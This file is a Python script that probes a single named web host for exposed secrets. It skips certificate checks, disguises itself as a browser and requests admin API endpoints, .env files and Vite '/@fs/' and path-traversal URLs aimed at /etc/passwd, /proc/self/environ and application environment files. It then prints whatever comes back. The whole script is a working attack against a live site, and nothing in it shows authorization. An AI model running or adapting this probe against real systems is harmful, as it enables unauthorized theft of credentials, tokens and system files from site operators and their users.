import json, time, urllib.request, urllib.error, ssl, sys

BASE = "https://g.hotkey.top"
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"

def get(path):
    url = BASE + path
    req = urllib.request.Request(url, headers={"User-Agent": UA, "Accept": "*/*"})
    try:
        r = urllib.request.urlopen(req, timeout=25, context=ctx)
        b = r.read(200000)
        return r.status, dict(r.headers), b
    except urllib.error.HTTPError as e:
        b = e.read(200000)
        return e.code, dict(e.headers), b
    except Exception as e:
        return "ERR", {}, str(e).encode()

paths = [
    "/api/health", "/api/turnstile-config", "/api/session", "/api/me",
    "/api/projects", "/api/billing-accounts", "/api/accounts", "/api/audit-logs",
    "/api/suppliers", "/api/principals", "/api/managers", "/api/domains",
    "/api/users", "/api/api-tokens", "/api/announcements", "/api/proxies",
    "/api/settlements", "/api/dashboard", "/api/upload-settings", "/api/webhook-settings",
    "/@vite/client", "/src/main.js", "/package.json", "/vite.config.js", "/vite.config.ts",
    "/.env", "/.env.local", "/.env.production", "/src/.env",
    "/@fs/etc/passwd", "/@fs/app/.env", "/@fs/app/package.json", "/@fs/app/vite.config.js",
    "/@fs/app/vite.config.ts", "/@fs/opt/app/.env", "/@fs/root/.env", "/@fs/proc/self/environ",
    "/@fs/proc/1/environ", "/@fs//app/.env", "/@fs/app/.env.local", "/@fs/srv/app/.env",
    "/@fs/usr/src/app/.env", "/@fs/workspace/.env", "/src/../.env", "/src/../../.env",
    "/src/main.js.map", "/index.html",
]

for p in paths:
    st, hd, b = get(p)
    txt = b.decode("utf-8", "replace")
    print("%s | %s | len=%d | ct=%s | srv=%s\n   %s" % (
        p, st, len(b), str(hd.get("Content-Type", ""))[:40], str(hd.get("Server", "")),
        txt[:300].replace("\n", "\\n").replace("\r", "")), flush=True)
    time.sleep(0.35)
print("== done")
